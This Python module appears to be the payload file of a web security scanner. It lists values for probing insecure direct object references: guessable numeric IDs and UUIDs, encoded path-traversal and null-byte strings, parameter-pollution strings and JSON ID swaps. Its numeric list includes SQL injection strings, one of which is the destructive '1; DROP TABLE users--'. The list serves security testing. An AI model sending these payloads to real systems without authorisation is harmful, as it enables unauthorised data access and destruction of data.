"""IDOR Standard Payloads"""
from typing import List

NUMERIC: List[str] = [
    "0", "1", "2", "-1", "99", "100", "999", "1000", "9999", "99999",
    "123456", "1234567", "999999999", "2147483647", "-2147483648",
    "1' OR '1'='1", "1; DROP TABLE users--", "1 UNION SELECT 1--",
]

UUID: List[str] = [
    "00000000-0000-0000-0000-000000000000",
    "00000000-0000-0000-0000-000000000001",
    "11111111-1111-1111-1111-111111111111",
    "ffffffff-ffff-ffff-ffff-ffffffffffff",
    "a0000000-0000-0000-0000-000000000001",
    "admin-0000-0000-0000-000000000001",
]

ENCODED: List[str] = [
    "MQ==", "Mg==", "Mw==", "NA==", "NQ==",  # Base64 1-5
    "../1", "..%2f1", "%2e%2e%2f1",
    "1%00", "1%00admin", "1/**/",
    "1#", "1--", "1;",
]

PARAMETER_POLLUTION: List[str] = [
    "id=1&id=2", "id=1&id=admin", "id[]=1&id[]=2",
    "user_id=1&user_id=2", "uid=1&uid=admin",
    "id=1,2,3", "id=1|2|3",
]

OBJECT_MANIPULATION: List[str] = [
    '{"id":1}', '{"id":2}', '{"id":"admin"}',
    '{"user_id":1}', '{"user_id":"00000000-0000-0000-0000-000000000001"}',
    '[1]', '[1,2]', '["admin"]',
]

def get_all_payloads() -> List[str]:
    return NUMERIC + UUID + ENCODED + PARAMETER_POLLUTION + OBJECT_MANIPULATION

__all__ = ['NUMERIC', 'UUID', 'ENCODED', 'PARAMETER_POLLUTION', 'OBJECT_MANIPULATION', 'get_all_payloads']
